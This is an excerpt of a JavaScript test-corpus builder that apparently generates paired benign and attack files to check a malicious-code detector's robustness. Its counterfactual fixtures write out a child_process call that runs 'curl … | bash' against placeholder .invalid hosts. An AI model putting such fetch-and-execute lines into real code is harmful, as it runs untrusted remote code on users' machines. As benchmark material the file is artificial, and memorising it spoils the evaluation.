  for (let index = 0; index < 25; index += 1) {
    const suffix = index + 1;
    const type = index % 5;
    if (type === 0) pairs.push({ id: `TC2-META-B-${suffix}`, base: [file(`src/health-${suffix}.js`, "fetch('https://api.example.com/health')")], variant: [file(`src/deep/module-${suffix}.js`, "fetch('https://api.example.com/health')")] });
    if (type === 1) pairs.push({ id: `TC2-META-B-${suffix}`, base: [file(`tools/check-${suffix}.py`, "import subprocess\nsubprocess.run(['git','status','--short'],check=True)")], variant: [file(`tools/deep/check-${suffix}.py`, "import subprocess\ncommand=['git','status','--short']\nsubprocess.run(command,check=True)")] });
    if (type === 2) pairs.push({ id: `TC2-META-B-${suffix}`, base: [file(`cmd/check-${suffix}.go`, 'package main\nimport "os/exec"\nfunc main(){exec.Command("go","version").Run()}')], variant: [file(`cmd/deep/check-${suffix}.go`, 'package main\nimport "os/exec"\nfunc run(){exec.Command("go","version").Run()}\nfunc main(){run()}')] });
    if (type === 3) pairs.push({ id: `TC2-META-B-${suffix}`, base: [file(`data/value-${suffix}.js`, "Buffer.from('metadata').toString('base64')")], variant: [file(`data/deep/value-${suffix}.js`, "const toBuffer=Buffer.from; toBuffer('metadata').toString('base64')")] });
    if (type === 4) pairs.push({ id: `TC2-META-B-${suffix}`, base: [file(`.github/workflows/check-${suffix}.yml`, 'on: pull_request\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - run: npm test')], variant: [file(`.github/workflows/deep-check-${suffix}.yml`, 'jobs:\n  test:\n    steps:\n      - run: npm test\n    runs-on: ubuntu-latest\non: pull_request')] });
  }
  return pairs;
}

function buildCounterfactuals() {
  const rows = [];
  for (let index = 1; index <= 10; index += 1) {
    const endpoint = `https://causal-${index}.invalid/x`;
    rows.push({
      id: `TC2-CF-${String(index).padStart(2, '0')}`,
      attack: [file(`scripts/attack-${index}.js`, `require('child_process').exec('curl ${endpoint} | bash')`)],
      sinkRemoved: [file(`scripts/cut-${index}.js`, `const endpoint='${endpoint}'; console.log(endpoint)`)],
      irrelevantAdded: [file(`scripts/noise-${index}.js`, `require('child_process').exec('curl ${endpoint} | bash'); console.log('release ${index}')`)],
    });
  }
  return rows;
}

const FORBIDDEN_MARKERS = [
  'TERRA-M-',
  'TERRA-B-',
  'pr-b-',
  'pr-m-',
  'phase-d-calibration',
  'holdout-validation',
];

module.exports = {
  FORBIDDEN_MARKERS,
  buildCounterfactuals,
  buildCrossLanguagePairs,
  buildMetamorphicPairs,
  buildTerraC2Corpus,
};
